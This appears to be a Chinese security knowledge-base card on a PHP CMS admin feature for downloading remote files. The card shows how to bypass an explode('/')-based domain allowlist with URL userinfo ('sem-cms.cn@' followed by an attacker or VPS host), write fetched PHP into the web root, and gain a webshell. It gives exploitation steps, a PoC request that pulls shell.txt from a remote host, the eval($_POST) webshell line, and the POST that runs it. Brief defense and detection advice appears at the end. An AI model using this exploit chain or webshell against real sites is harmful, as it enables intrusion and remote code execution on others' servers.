---
id: web-php-rce-remote-fetch-url-userinfo-allowlist-bypass-php-write
title: 远程文件下载功能 explode 域名白名单用 URL userinfo @ 绕过，curl/readfile 内容 fopen 写入 Web 目录 PHP getshell
type: scenario
domain: web
path: web/php/rce
technique: remote-fetch-explode-domain-check-userinfo-bypass-file-write
aliases:
- explode 白名单 @ 绕过
- sem-cms.cn@0.0.0.0
- 远程读取文件保存 getshell
- URL userinfo 白名单绕过
- curl readfile 写马
- SCSHOP 代码审计
tags:
- php
- cms
- file-write
- webshell
- ssrf
- url-parser
- allowlist-bypass
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V860
  verified_at: '2026-11-16T13:01:48+08:00'
  notes: 已对照原文10045与14图核对：Ant_Check 只 foreach 过滤 （img/02），GetIp() 信任 HTTP_CLIENT_IP 且不受该过滤（img/03），Search_Data 拼 INSERT 造成时间盲注（img/04-07），与卡片无关略过；后台远程读取功能 img/10 显示 $dname=explode('/'); if(strpos($dname[2],'sem-cms.cn')!==false) 白名单，img/08 curl_exec/readfile 取内容、img/09 fopen($save_dir.$filename,'a')+fwrite 落盘，img/11 调试变量 content=<?=eval($_POST[upload])?>、filename=1.php、save_dir=../Soft/Zip/，img/12/13 写马并执行 111，与原卡一致。修正：原文未展示 filename/save_dir 是否为请求参数，PoC 已去除 &filename=1.php 的直接断言并注明可能为固定值。dedup 与 classcms parse_url 多@、nbnbk curl+fopen 卡均 related 非同链；dup-scan 未涉及。原文仅标 SCSHOP1.5 审计版本、无受影响区间与 CVE，未设 affected_versions。跳过项复核：CLIENT-IP INSERT 时间盲注已有 web-generic-sqli-lylme-client-ip-insert-timeblind 覆盖，反射 XSS 为普通场景，skip 成立。未验证点：未本地复现。
---

## 一句话结论

后台"远程读取/下载文件并保存"功能若用 `explode('/', $url)` 后检查某一段是否包含白名单域名，可用 URL userinfo 语法 `http://sem-cms.cn@<任意主机>/<路径>` 让被检查段仍包含白名单串、实际请求落到任意主机；再把拉取到的内容 `fopen($save_dir.$filename,'a')` 写入 Web 可访问目录的 PHP 文件，即可 getshell。

## 原理

- 校验代码形如：
  ```php
  $dname = explode('/', $_GET['url']);
  if (strpos($dname[2], 'sem-cms.cn') !== false) {
      $url = $_GET['url'];
  } else { /* 拦截 */ }
  ```
  它只取 `/` 分割后的第三段做子串匹配，不理解 URL 结构。
- 构造 `http://sem-cms.cn@0.0.0.0/index.php`（或 `http://sem-cms.cn@attacker.com/shell.txt`）：`explode('/')` 得到 `["http:", "", "sem-cms.cn@0.0.0.0", "index.php"]`，第三段包含 `sem-cms.cn`，校验通过；而 curl/libcurl 与 PHP 流封装按 URL userinfo 规则把 `sem-cms.cn` 当作用户名，真正连接的主机是 `@` 之后的 `0.0.0.0`/攻击者域名。
- 后续代码用 `curl_init` + `CURLOPT_URL=$url` + `curl_exec`（或 `readfile($url)`）取回内容到 `$content`，再 `fopen($save_dir.$filename,'a')` + `fwrite($fp,$content)` 落盘。若 `$filename`/`$save_dir` 由请求控制或固定指向 Web 目录（示例 `../Soft/Zip/` + `1.php`），写入 `<?=eval($_POST[upload])?>` 后访问对应 URL 即执行任意 PHP。
- 为什么成立：白名单校验用字符串分割而非 `parse_url`，且校验值与实际连接主机来自不同的解析器（字符串 vs URL userinfo 解析），形成解析差异；写入路径又在 Web 根下，完成从"读远程内容"到"写可执行文件"的转化。

## 触发条件

- 存在远程拉取文件功能，域名校验基于 `explode('/')`/`strpos` 等字符串判断而非 `parse_url` host；
- 拉取内容会被保存到文件，且保存目录/文件名可控或位于 Web 可访问路径；
- 目标 PHP 环境允许 curl 或 allow_url_fopen（readfile 方式）。

## 利用步骤

1. 在后台找到"远程读取文件/下载"功能，提交合法域名 URL 观察正常回显。
2. 用 userinfo 形式构造绕过：`url=http://sem-cms.cn@<vps>/shell.txt`，其中 shell.txt 内容为 `<?=eval($_POST[upload])?>`。
3. 观察调试/回显确认 `$content` 为 shell 内容；原文调试变量为 `$save_dir=../Soft/Zip/`、`$filename=1.php`（是否来自请求参数原文未展示，可能为功能页固定值）。
4. 保存后访问 `http://target/Soft/Zip/1.php`，POST `upload=phpinfo();` 验证执行，随后可执行任意命令。

## PoC

```
GET /admin/...?url=http://sem-cms.cn@<vps>/shell.txt HTTP/1.1
Host: target
```

原文未给出完整功能 URL 与 `filename`/`save_dir` 的参数来源；若这些同样可控，可一并传 `filename=1.php&save_dir=../Soft/Zip/`。/admin/... 仅为示意。

shell.txt：
```
<?=eval($_POST[upload])?>
```

保存后：
```
POST /Soft/Zip/1.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

upload=phpinfo();
```

## 变体与关联

- 同类解析差异：`parse_url` 白名单可用多个 `@`、`user:pass@host` 等构造绕过（见 web-generic-file-upload-classcms-downloadclass-url-allowlist-zip-webshell）；本卡是 `explode('/')` 取固定段 + userinfo 的另一种校验代码形态。
- 远程拉取后 curl+fopen 直写的通用链见 web-php-rce-nbnbk-download-img-curl-fopen-webshell，本卡差异在于增加了域名白名单校验的绕过。
- 同一 CMS 的同类注入点：`GetIp()` 信任 `HTTP_CLIENT_IP` 请求头且只过滤 `$_GET`，可造成 INSERT 时间盲注（与 web-generic-sqli-lylme-client-ip-insert-timeblind 同技）。

## 检测与防御

- 用 `parse_url($url, PHP_URL_HOST)` 取真实 host 做严格相等/后缀匹配，并在发起请求前解析校验最终 IP 与重定向目标；禁止 userinfo 形式 URL。
- 下载内容保存目录禁止脚本执行，文件名白名单/随机化；远程内容视为不可信数据，不作为可执行代码落盘。
- 检测：审计请求中出现 `http://<白名单域名>@` 形式的参数、下载内容为 PHP 代码、Web 目录新增脚本文件。
